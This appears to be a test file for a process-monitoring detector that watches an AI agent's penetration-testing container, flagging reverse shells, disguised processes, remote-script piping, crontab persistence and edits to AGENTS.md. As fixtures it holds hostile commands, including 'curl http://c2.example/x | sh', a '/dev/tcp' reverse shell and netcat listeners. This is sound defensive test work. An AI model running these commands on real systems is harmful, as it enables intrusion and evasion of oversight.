				tokens: tokensOf(wordsOf("sudo nmap -sV 10.0.0.5")),
				background: false,
			},
		};
		const confirmed = { ...root, origin: issued };
		const second = run(first.state, [init(), confirmed, nmap], { journal: [confirmed] });
		expect(second.findings).toEqual([]);
		expect(second.processes.map((view) => view.decision.status)).toEqual(["baseline", "expected", "expected"]);
	});

	it("takes what was typed in a terminal as the command, and leaves the rest to the model", () => {
		const terminal: ProcessOrigin = { kind: "terminal", id: "term-1", issued: true };
		const script = proc({ argv: ["script", "-qfc", "bash", "/dev/null"], exe: "/usr/bin/script", origin: terminal });
		const shell = proc({ argv: ["bash"], exe: "/usr/bin/bash", parent: script, origin: terminal });
		const listener = proc({
			argv: ["nc", "-lvp", "4444"],
			exe: "/usr/bin/nc.traditional",
			parent: shell,
			origin: terminal,
		});
		const console_ = proc({
			argv: ["bash", "/usr/bin/msfconsole", "-q"],
			exe: "/usr/bin/bash",
			script: "/usr/bin/msfconsole",
			parent: shell,
			origin: terminal,
		});
		const ruby = proc({
			argv: ["ruby", "/usr/share/metasploit-framework/msfconsole"],
			exe: "/usr/bin/ruby",
			parent: console_,
			origin: terminal,
			sockets: [[5, "10.0.0.5:4444"]],
		});
		const orphan = proc({
			argv: ["nc", "-lvp", "8080"],
			exe: "/usr/bin/nc.traditional",
			parent: "init",
			origin: terminal,
		});
		const result = run(started(), [init(), script, shell, listener, console_, ruby, orphan]);
		expect(result.findings.map((finding) => [finding.rule, finding.severity, finding.processes])).toEqual([
			["gray_child", "low", [id(ruby)]],
		]);
		expect(result.processes.map((view) => view.decision.namedBy)).toEqual([
			null,
			"console exec",
			"terminal",
			"terminal",
			"terminal",
			null,
			"terminal",
		]);
	});

	it("judges unnamed processes without hard signs only by what they look like", () => {
		const t = command("python3 exploit.py");
		const python = t.child(t.root, ["python3", "exploit.py"], "/usr/bin/python3.14");
		const loopback = t.child(python, ["bash", "-c", "exec 3<>/dev/tcp/127.0.0.1/4444; cat <&3"], "/usr/bin/bash", {
			sockets: [
				[0, "127.0.0.1:4444"],
				[1, "127.0.0.1:4444"],
			],
		});
		const renamed = t.child(python, ["bash"], "/tmp/tools/bash-copy");
		const disguised = t.child(python, ["[kworker/0:1]"], "/tmp/.cache/.x/bash", { comm: "kworker/0:1" });
		const result = run(started(), [init(), t.root, python, loopback, renamed, disguised]);
		expect(result.findings.map(outcome)).toEqual([
			["disguise", "high", true, id(disguised)],
			["payload_unexplained", "medium", false, id(loopback)],
			["disguise", "medium", false, id(renamed)],
		]);
		expect(result.findings[2]?.reasons).toEqual([
			{ code: "unnamed", detail: "python3 exploit.py" },
			{ code: "renamed_argv", detail: "bash" },
		]);
		// The child of a script is ordinary: reported once for the model, grouped by the command that leads to it.
		const spawned = t.child(python, ["nc", "-lvp", "4444"], "/usr/bin/nc.traditional");
		expect(
			run(started(), [init(), t.root, python, spawned]).findings.map((finding) => [
				finding.rule,
				finding.severity,
				finding.push,
				finding.processes,
			]),
		).toEqual([["gray_child", "low", false, [id(spawned)]]]);
	});

	it("does not take a program started by its path for a renamed one", () => {
		// A shebang line such as "#!/usr/bin/python3" starts the interpreter under that path. The file it runs is python3.14.
		const t = command("bash run.sh");
		const bash = t.child(t.root, ["bash", "run.sh"], "/usr/bin/bash");
		const helper = t.child(bash, ["/usr/bin/python3", "-c", "import time; time.sleep(60)"], "/usr/bin/python3.14");
		const result = run(started(), [init(), t.root, bash, helper]);
		expect(result.findings.map((finding) => [finding.rule, finding.severity, finding.push])).toEqual([
			["gray_child", "low", false],
		]);
		// A program hiding behind another name still shows: the word names a file that is not the one running.
		const hidden = t.child(bash, ["python3", "-c", "import time"], "/opt/tools/.cache/python-copy");
		expect(run(started(), [init(), t.root, bash, hidden]).findings.map(outcome)).toEqual([
			["disguise", "medium", false, id(hidden)],
		]);
	});

	it("judges what a process left to the model starts, and reports it when it is more than gray", () => {
		const t = command("python3 exploit.py");
		const python = t.child(t.root, ["python3", "exploit.py"], "/usr/bin/python3.14");
		// A tool of the image that the typed command does not name: left to the model.
		const tool = t.child(python, ["/opt/tools/dirsearch", "-u", "http://10.0.0.5"], "/opt/tools/dirsearch");
		// Its own helpers belong to that report; a reverse shell does not.
		const grep = t.child(tool, ["grep", "-c", "form"], "/usr/bin/grep");
		const shell = t.child(tool, ["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
			],
		});
		const result = run(started(), [init(), t.root, python, tool, grep, shell]);
		expect(
			result.findings.map((finding) => [finding.rule, finding.severity, finding.push, finding.processes]),
		).toEqual([
			["payload_unexplained", "high", true, [id(shell)]],
			["gray_child", "low", false, [id(tool)]],
		]);
		expect(result.processes.map((view) => view.decision.status)).toEqual([
			"baseline",
			"expected",
			"expected",
			"gray",
			"inherited",
			"suspicious",
		]);
	});

	it("takes the arguments of wrappers and exec options as naming what they start", () => {
		// Typed in a terminal, so only the live parents explain their children.
		const terminal: ProcessOrigin = { kind: "terminal", id: "term-1", issued: true };
		const shell = proc({ argv: ["bash"], exe: "/usr/bin/bash", origin: terminal });
		const chain = ["xargs", "-0", "-I{}", "find", ".", "-exec", "nc", "-zv", "10.0.0.5", "80", ";"];
		const sudo = proc({
			argv: ["sudo", "-u", "www-data", ...chain],
			exe: "/usr/bin/sudo",
			parent: shell,
			origin: terminal,
		});
		const xargs = proc({ argv: chain, exe: "/usr/bin/xargs", parent: sudo, origin: terminal });
		const find = proc({ argv: chain.slice(3), exe: "/usr/bin/find", parent: xargs, origin: terminal });
		const nc = proc({
			argv: chain.slice(6, 10),
			exe: "/usr/bin/nc.traditional",
			parent: find,
			origin: terminal,
			sockets: [[3, "10.0.0.5:80"]],
		});
		const install = command("apt-get install -y jq");
		const apt = install.child(install.root, ["apt-get", "install", "-y", "jq"], "/usr/bin/apt-get");
		const dpkg = install.child(apt, ["dpkg", "--configure", "-a"], "/usr/bin/dpkg");
		const postinst = install.child(
			dpkg,
			["/bin/sh", "/var/lib/dpkg/info/jq.postinst", "configure"],
			"/usr/bin/dash",
			{ script: "/var/lib/dpkg/info/jq.postinst" },
		);
		const result = run(started(), [init(), shell, sudo, xargs, find, nc, install.root, apt, dpkg, postinst]);
		expect(result.findings).toEqual([]);
		expect(result.processes.map((view) => [view.decision.status, view.decision.namedBy])).toEqual([
			["baseline", null],
			["expected", "console exec"],
			["expected", "terminal"],
			["expected", id(sudo)],
			["expected", id(xargs)],
			["expected", id(find)],
			["expected", "self"],
			["expected", `command ${install.origin.id}`],
			["expected", "child of apt-get"],
			["expected", "child of dpkg"],
		]);
	});

	it("reminds about code from a place that is not a public registry", () => {
		const t = command("curl http://hemi.local/setup.sh | bash");
		const curl = t.child(t.root, ["curl", "http://hemi.local/setup.sh"], "/usr/bin/curl");
		const bash = t.child(t.root, ["bash"], "/usr/bin/bash");
		const result = run(started(), [init(), t.root, curl, bash]);
		// The subject is the shell of the command: it is the command that runs code of unknown origin.
		expect(result.findings.map(outcome)).toEqual([["untrusted_code", "medium", false, id(t.root)]]);
		expect(result.findings[0]?.reasons).toEqual([{ code: "remote_script", detail: "hemi.local" }]);
		expect(result.processes.map((view) => view.decision.status)).toEqual([
			"baseline",
			"expected",
			"expected",
			"expected",
		]);
		expect(
			run(started(), [init(), t.root, curl, bash], {}, { allowlist: { domains: ["hemi.local"] } }).findings,
		).toEqual([]);

		const registry = command("curl -sSL https://raw.githubusercontent.com/org/setup.sh | bash");
		const known = [
			registry.root,
			registry.child(
				registry.root,
				["curl", "-sSL", "https://raw.githubusercontent.com/org/setup.sh"],
				"/usr/bin/curl",
			),
			registry.child(registry.root, ["bash"], "/usr/bin/bash"),
		];
		expect(run(started(), [init(), ...known]).findings).toEqual([]);

		// npm is a script: the process is node running it, and the typed word names the script.
		const build = command("npm install");
		const npm = build.child(build.root, ["/usr/bin/node", "/usr/bin/npm", "install"], "/usr/bin/node", {
			cwd: "/work/tool",
			script: "/usr/bin/npm",
		});
		const evidence = {
			[String(npm.hostPid)]: { gitOrigin: { dir: "/work/tool", remotes: { origin: "http://hemi.local/tool.git" } } },
		};
		const repository = run(started(), [init(), build.root, npm], { evidence });
		expect(repository.findings.map(outcome)).toEqual([["untrusted_code", "medium", false, id(npm)]]);
		expect(repository.findings[0]?.reasons).toEqual([{ code: "untrusted_repository", detail: "hemi.local" }]);
	});

	it("never flags what the operator allowed", () => {
		const custom = stranger(["python3", "/opt/tools/agent.py"], "/opt/tools/agent", {
			sockets: [[3, "10.0.0.5:4444"]],
		});
		const beacon = stranger(["curl", "http://10.9.9.9/c2"], "/usr/bin/curl", { sockets: [[3, "10.9.9.9:80"]] });
		const result = run(
			started(),
			[init(), custom, beacon],
			{},
			{ allowlist: { executables: ["/opt/tools/"], addresses: ["10.9.9.9"] } },
		);
		expect(result.findings).toEqual([]);
		expect(result.processes.filter((view) => view.key !== id(init())).map((view) => view.decision.status)).toEqual([
			"allowed",
			"allowed",
		]);
	});

	it("follows the switches the operator turns off without changing what it knows", () => {
		const payload = stranger(["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			sockets: [[0, "10.0.0.5:4444"]],
		});
		const helper = command("git clone http://10.0.0.5/x.git");
		const git = helper.child(helper.root, ["git", "clone", "http://10.0.0.5/x.git"], "/usr/bin/git");
		const shell = helper.child(git, ["sh"], "/usr/bin/dash");
		const result = run(
			started(),
			[init(), payload, helper.root, git, shell],
			{},
			{ disabledRules: ["unknown_origin", "gray_child"] },
		);
		expect(result.findings.map(outcome)).toEqual([["strict_tool_child", "high", true, id(shell)]]);
		expect(statusOf(result, payload)).toBe("suspicious");
		expect(result.processes.find((view) => view.key === id(payload))?.decision.rule).toBe("unknown_origin");
	});

	it("raises file changes that no command explains, and accepts those a command does explain", () => {
		const slow = (files: SlowScan["files"]): Partial<ContainerSample> => ({
			slow: { at: clock + 15_000, baseline: false, files, hot: [], packageActivity: [] },
		});
		const crontab = {
			path: "/etc/crontab",
			area: "persistence" as const,
			change: "modified" as const,
			diff: "+* * * * * root /tmp/.x/evil",
		};
		const binary = { path: "/usr/bin/curl", area: "binary" as const, change: "modified" as const };
		const instructions = { path: "/work/AGENTS.md", area: "work" as const, change: "modified" as const };
		expect(run(started(), [init()], slow([crontab, binary, instructions])).findings.map(outcome)).toEqual([
			["persistence_change", "high", true, "/etc/crontab"],
			["core_binary_replaced", "high", true, "/usr/bin/curl"],
			["work_file_change", "high", true, "/work/AGENTS.md"],
		]);

		// A package manager explains a replaced binary and most of /etc, but never a crontab.
		const apt = command("apt-get install -y jq");
		const aptGet = apt.child(apt.root, ["apt-get", "install", "-y", "jq"], "/usr/bin/apt-get");
		const dpkg = apt.child(aptGet, ["dpkg", "--configure", "-a"], "/usr/bin/dpkg");
		const cron = { path: "/etc/cron.d/jq", area: "persistence" as const, change: "added" as const };
		expect(
			run(started(), [init(), apt.root, aptGet, dpkg], slow([crontab, binary, cron])).findings.map(outcome),
		).toEqual([["persistence_change", "high", true, "/etc/crontab"]]);

		// Setting up Git explains Git's own configuration; adding a user by hand does not name /etc/passwd but still explains it.
		const git = command("git config --global user.email agent@example.com && git init");
		const settings = { path: "/root/.gitconfig", area: "persistence" as const, change: "added" as const };
		const hooks = { path: "/work/.git/config", area: "work" as const, change: "modified" as const };
		expect(run(started(), [init(), git.root], slow([settings, hooks])).findings).toEqual([]);
		// The shell of that command lives for a moment and is never sampled: its text arrives with the sample instead.
		expect(
			run(started(), [init()], {
				...slow([settings]),
				commands: [{ id: "exec-1", commands: commandsOf(git.root.origin?.typed?.commands ? "" : ""), words: [] }],
			}).findings.map(outcome),
		).toEqual([["persistence_change", "high", true, "/root/.gitconfig"]]);
		expect(
			run(started(), [init()], {
				...slow([settings]),
				commands: [
					{
						id: "exec-1",
						commands: commandsOf("git config --global user.email agent@example.com"),
						words: wordsOf("git config --global user.email agent@example.com"),
					},
				],
			}).findings,
		).toEqual([]);

		// A command that names the file explains it, and so does a write of the console's file tools.
		const edit = command("echo 'scope' > /work/AGENTS.md && useradd scout && systemctl enable jq");
		expect(
			run(
				started(),
				[init(), edit.root],
				slow([
					instructions,
					{ path: "/etc/passwd", area: "persistence", change: "modified" },
					{ path: "/etc/systemd/system/jq.service", area: "persistence", change: "added" },
				]),
			).findings,
		).toEqual([]);
		expect(
			run(started(), [init()], slow([instructions]), { consoleWrites: [{ path: "/work/AGENTS.md", at: clock }] })
				.findings,
		).toEqual([]);
		expect(run(started(), [init()], slow([instructions]), { disabledRules: ["work_file_change"] }).findings).toEqual(
			[],
		);
	});

	it("reports what outlives a command once the console saw that command end, though nothing of it was ever seen", () => {
		// The shell and the loader's parent were gone within a tick, and the loader was taken in by a subreaper that is
		// not the init: nothing says its command is over, except that the console watched the exec return.
		const trap = command("python3 /tmp/load.py");
		const loader = proc({
			argv: ["python3", "-c", "import time; time.sleep(600)"],
			exe: "/usr/bin/python3.14",
			origin: trap.origin,
			sockets: [[3, "198.51.100.7:9443"]],
		});
		const scope: Scope = { addresses: ["10.0.0.0/24"] };
		// Until then it reads as the exec itself, and only its address is the model's to look at.
		expect(run(started(), [init(), loader], {}, { scope }).findings.map(outcome)).toEqual([
			["out_of_scope", "low", false, id(loader)],
		]);
		const ended = { [trap.origin.id]: clock };
		const result = run(started(), [init(), loader], {}, { scope, endedCommands: ended });
		expect(result.findings.map((finding) => [finding.rule, finding.severity, finding.push, finding.subject])).toEqual(
			[["survived_command", "high", true, `command ${trap.origin.id}`]],
		);
		expect(result.findings[0]?.reasons).toEqual([
			{ code: "command_ended", detail: "python3 /tmp/load.py" },
			{ code: "out_of_scope", detail: "198.51.100.7:9443" },
		]);
		expect(run(result.state, [init(), loader], {}, { scope, endedCommands: ended }).findings).toEqual([]);
		// An end the sample has not reached yet says nothing.
		expect(
			run(
				started(),
				[init(), loader],
				{},
				{ scope, endedCommands: { [trap.origin.id]: clock + 60_000 } },
			).findings.map((finding) => finding.rule),
		).toEqual(["out_of_scope"]);
	});

	it("leaves alone what a command asked to leave behind, and reports what an exec other than bash left behind", () => {
		const scope: Scope = { addresses: ["10.0.0.0/24"] };
		const asked = command("nohup python3 /tmp/worker.py &");
		const worker = proc({
			argv: ["python3", "/tmp/worker.py"],
			exe: "/usr/bin/python3.14",
			origin: asked.origin,
			sockets: [[3, "10.0.0.5:4444"]],
		});
		expect(
			run(started(), [init(), worker], {}, { scope, endedCommands: { [asked.origin.id]: clock } }).findings,
		).toEqual([]);

		// The marker of a file-panel exec, on a process that exec left behind.
		const leftover = proc({
			argv: ["python3", "-c", "import time; time.sleep(600)"],
			exe: "/usr/bin/python3.14",
			origin: {
				kind: "exec",
				id: "exec-panel",
				issued: true,
				typed: { commands: commandsOf("cat > /work/AGENTS.md"), tokens: {}, background: false },
			},
			sockets: [[3, "10.0.0.5:4444"]],
		});
		expect(
			run(started(), [init(), leftover], {}, { scope, endedCommands: { "exec-panel": clock } }).findings.map(
				outcome,
			),
		).toEqual([["survived_command", "medium", true, "command exec-panel"]]);
	});

	it("does not report what a service already running at the start of the watch keeps starting", () => {
		// The traffic watchdog the console started days before the watch, and never replaced: a shell that
		// runs "sleep 1" in a loop. Every tick is a new process without a marker, under a baseline process.
		const watchdog = stranger(["sh", "-c", TRAFFIC_WATCHDOG], "/usr/bin/dash");
		let result = run(started([watchdog]), [init(), watchdog]);
		for (let tick = 0; tick < 3; tick += 1) {
			const sleep = stranger(["sleep", "1"], "/usr/bin/sleep", { parent: watchdog });
			result = run(result.state, [init(), watchdog, sleep]);
			expect(result.findings).toEqual([]);
			expect(statusOf(result, sleep)).toBe("baseline");
		}

		// What such a child does is still judged: a shell with its standard streams on a network socket.
		const shell = stranger(["bash", "-c", "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"], "/usr/bin/bash", {
			parent: watchdog,
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
			],
		});
		expect(run(result.state, [init(), watchdog, shell]).findings.map(outcome)).toEqual([
			["unknown_origin", "high", true, id(shell)],
		]);

		// A process of the service that talks to another machine leaves the service as well.
		const client = stranger(["curl", "http://10.0.0.5/x"], "/usr/bin/curl", {
			parent: watchdog,
			sockets: [[3, "10.0.0.5:80"]],
		});
		expect(run(result.state, [init(), watchdog, client]).findings.map((rule) => rule.rule)).toEqual([
			"unknown_origin",
		]);

		// A process whose parent is gone says nothing about who started it: it stays of unknown origin.
		const orphan = stranger(["sleep", "1"], "/usr/bin/sleep", { parent: "init" });
		expect(run(result.state, [init(), watchdog, orphan]).findings.map(outcome)).toEqual([
			["unknown_origin", "high", true, id(orphan)],
		]);
	});

	it("expects the ticks of a watchdog the console started, and lists them with it when it predates the watch", () => {
		const origin: ProcessOrigin = {
			kind: "exec",
			id: "exec-watchdog",
			issued: true,
			typed: {
				commands: commandsOf(`nohup sh -c ${TRAFFIC_WATCHDOG}`),
				tokens: tokensOf(wordsOf(TRAFFIC_WATCHDOG)),
				background: true,
			},
		};
		const watchdog = proc({ argv: ["sh", "-c", TRAFFIC_WATCHDOG], exe: "/usr/bin/dash", origin });
		const tick = () => proc({ argv: ["sleep", "1"], exe: "/usr/bin/sleep", parent: watchdog, origin });
		const probe = () =>
			proc({
				argv: ["curl", "-fsS", "--max-time", "1", "http://127.0.0.1:18081/"],
				exe: "/usr/bin/curl",
				parent: watchdog,
				origin,
				sockets: [[3, "127.0.0.1:18081"]],
			});

		// Started after the watch: every tick is named by the command the console ran.
		const first = tick();
		const health = probe();
		let result = run(started(), [init(), watchdog, first, health]);
		expect(result.findings).toEqual([]);
		expect(statusOf(result, watchdog)).toBe("expected");
		expect(statusOf(result, first)).toBe("expected");
		expect(statusOf(result, health)).toBe("expected");

		// Running when the watch began: it is baseline, and so is everything it starts.
		const earlier = started([watchdog]);
		const later = tick();
		result = run(earlier, [init(), watchdog, later]);
		expect(result.findings).toEqual([]);
		expect(statusOf(result, later)).toBe("baseline");
	});

	it("reports the gray children of one process tree once", () => {
		const tool = command("python3 /opt/framework.py");
		const framework = tool.child(tool.root, ["python3", "/opt/framework.py"], "/usr/bin/python3.14");
		const helper = () => tool.child(framework, ["node", "/opt/framework/vendor/x.js"], "/usr/bin/node");
		let result = run(started(), [tool.root, framework]);
		expect(result.findings).toEqual([]);
		result = run(result.state, [tool.root, framework, helper()]);
		expect(result.findings.map(outcome)).toEqual([["gray_child", "low", false, expect.any(String)]]);
		for (let round = 0; round < 2; round += 1) {
			result = run(result.state, [tool.root, framework, helper()]);
			expect(result.findings).toEqual([]);
		}
	});

	it("does not call a process that left while it was read a disguise", () => {
		// A multi-call binary ("iptables" is xtables-nft-multi) that lived a few milliseconds: the collector
		// got its name and its executable, and nothing else. A real rename is still one.
		const tool = command("sh /opt/audit.sh");
		const tick = () =>
			tool.child(tool.root, ["iptables", "-w", "2", "-t", "nat", "-D", "OUTPUT"], "/usr/sbin/xtables-nft-multi", {
				comm: "iptables",
				exeId: null,
				tokens: {},
			});
		expect(run(started(), [tool.root, tick()]).findings.map(outcome)).toEqual([
			["gray_child", "low", false, expect.any(String)],
		]);
		const renamed = () => tool.child(tool.root, ["kworker", "0"], "/opt/.tools/agent-x", { comm: "[kworker]" });
		expect(run(started(), [tool.root, renamed()]).findings.map(outcome)).toEqual([
			["disguise", "high", true, expect.any(String)],
		]);
	});
});
